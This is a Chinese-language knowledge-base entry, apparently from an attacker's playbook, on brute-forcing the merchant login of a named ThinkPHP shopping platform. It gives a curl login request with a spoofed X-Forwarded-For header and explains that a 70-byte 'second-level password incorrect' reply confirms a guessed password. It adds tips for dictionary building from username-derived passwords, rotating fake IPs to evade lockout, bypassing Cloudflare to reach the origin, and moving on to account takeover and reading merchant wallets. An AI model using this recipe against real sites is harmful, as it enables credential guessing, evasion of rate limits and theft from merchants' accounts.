# 鲸商城PRO 商户端登录响应三态：70B「二级密码不正确」= 口令已命中

产品：鲸商城PRO（ThinkPHP 商城，商户端 API 前缀 `/merchantApi`）。
入口：`POST /merchantApi/user/login`（application/json），镜像站 `m.<domain>` 与主站 `f.<domain>` 同构、共用账号体系。
本文只讲**响应分流与「口令层已突破」的判定**；完整接管（拿 merchant_token 后读档案/钱包/流水）见 kb 801，账号枚举见 kb 611，XFF 绕锁定见 kb 600。

> 凭据已脱敏：`<MERCHANT_USER>` / `<PWD>` / `<MERCHANT_TOKEN>`。
> 命中口令的形态特征（可作字典构造参考，不含真值）：账号为字母+数字串，口令为其**大写形式 + 账号末字符**（典型的"用户名派生口令"）。

## 1. 请求

```bash
curl -s --noproxy '*' -X POST 'https://<MIRROR_HOST>/merchantApi/user/login' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: <RANDOM_PUBLIC_IP>' \
  --data '{"username":"<MERCHANT_USER>","password":"<PWD>"}'
```

## 2. 三态判据（关键）

| HTTP | body 大小 | msg | 含义 | 处置 |
|---|---|---|---|---|
| 200 | ~76B | `用户名或密码不正确`（`code:0`, `data:null`） | 用户名或口令错 | 继续下一组候选 |
| 200 | **~70B** | **`二级密码不正确`**（`code:0`, `data:null`） | **用户名与口令均正确**，服务端已进入二级密码（safecode）校验 | 口令命中，停手记录，转 safecode |
| 200 | ~114B | `登录成功`（`code:1`, `data.merchant_token` 非空） | 完整接管 | 转 kb 801 的 token 复用与数据面遍历 |

三档都是 HTTP 200、`code` 只有 0/1，**唯一可靠的分流信号是 msg 文案 / body 长度**。
只匹配 `code==1` 的脚本会把 70B 的命中行当失败丢弃 —— 这是本条最需要避免的误判。

真实回显形态（脱敏，含 time）：

```json
// 70B 命中（口令正确）
{"code":0,"msg":"二级密码不正确","time":1794174186,"data":null}

// 76B 阴性对照（口令错）
{"code":0,"msg":"用户名或密码不正确","time":1794174281,"data":null}
```

## 3. 为什么 70B 足以判定口令正确

- 服务端只有在用户名+口令校验**通过之后**才会去校验 safecode，因此出现「二级密码不正确」意味着前两层已经过了；
- 同一账号下任意错误口令统一落到 76B，两支文案与 body 长度（70 vs 76）在多次请求中稳定复现，不随 time 抖动；
- 因此 70B 不是"边界情况"或"参数错误"，而是可审计的口令正确性信号（相当于一个安全的、不会误报的凭据校验 oracle）。

## 4. 命中之后

1. **不要继续对该账号刷口令**：口令已对，继续打只会叠加风控与告警。
2. **拿不到 merchant_token** → 不能直接调用 `/merchantApi/user/userinfo`、`/user/wallet`、`/user/moneyLog`（kb 801 的数据面）。
3. 剩余门是二级密码（safecode），一般走短信/独立密码体系：
   - 优先找 safecode 的**重置/找回流程**是否同样存在 oracle 或弱校验（属新面，需单独验证）；
   - 或从其它未授权接口侧向补信息（同产品的商户档案面见 kb 771）；
   - 若确需定向尝试，限额 ≤3–5 次并换 XFF，做好锁定记录。
4. 两个域名各确认一次：镜像站与主站共用账号体系（kb 801 已证 token 跨域通用），口令在两边应一致。

## 5. 队列化时的实现要点

- 每发必须记录四元组 `(http_code, body_bytes, msg, 候选口令)`，按 msg 三档分流，而不是 `code==1` 单判据；
- 命中 70B 与命中 114B 一样要写入 HIT 文件（建议打不同标记，如 `PWD_HIT_SAFECODE` vs `PWD_HIT_TOKEN`），因为二者后续动作完全不同；
- 命中后把该账号从后续字典轮次剔除；
- 逐请求随机 `X-Forwarded-For`，间隔 ≥1.5–3s；目标在 CF 后必须 `--noproxy '*'` 直连源站。

## 6. 排查表

| 现象 | 原因 / 处理 |
|---|---|
| 全部 76B | 口令确错；或 XFF 未生效导致中途锁死（回 kb 600 做对照实验） |
| 出现 `操作频繁请10分钟后重试` | 同一 XFF 打满；改随机 XFF |
| 403 / `cf-mitigated: challenge` | 走了代理或 UA 可疑；`--noproxy '*'` + 浏览器 UA |
| 1015 / 429 | 出口速率过高；拉长间隔或换出口 |
| 200 但 msg 为参数错误 | Content-Type 非 json，或 `/merchantApi` 大小写不符 |
| 只有 70B 却记成失败 | 判据写错（只匹配 code==1）；按 msg/长度分流 |

## 7. 结论

- 该登录接口是**三态**而非两态：口令错 / 口令对但 safecode 未过 / 完全成功。
- 70B 分支是可复用的口令正确性 oracle，也是弱口令审计中最容易被漏掉的一类命中。
- 本条记录的是"口令层已突破、仅剩 safecode"的中间成果（medium）；一旦 safecode 被有界突破即可升级为完整接管，走 kb 801 的 token 与数据面流程。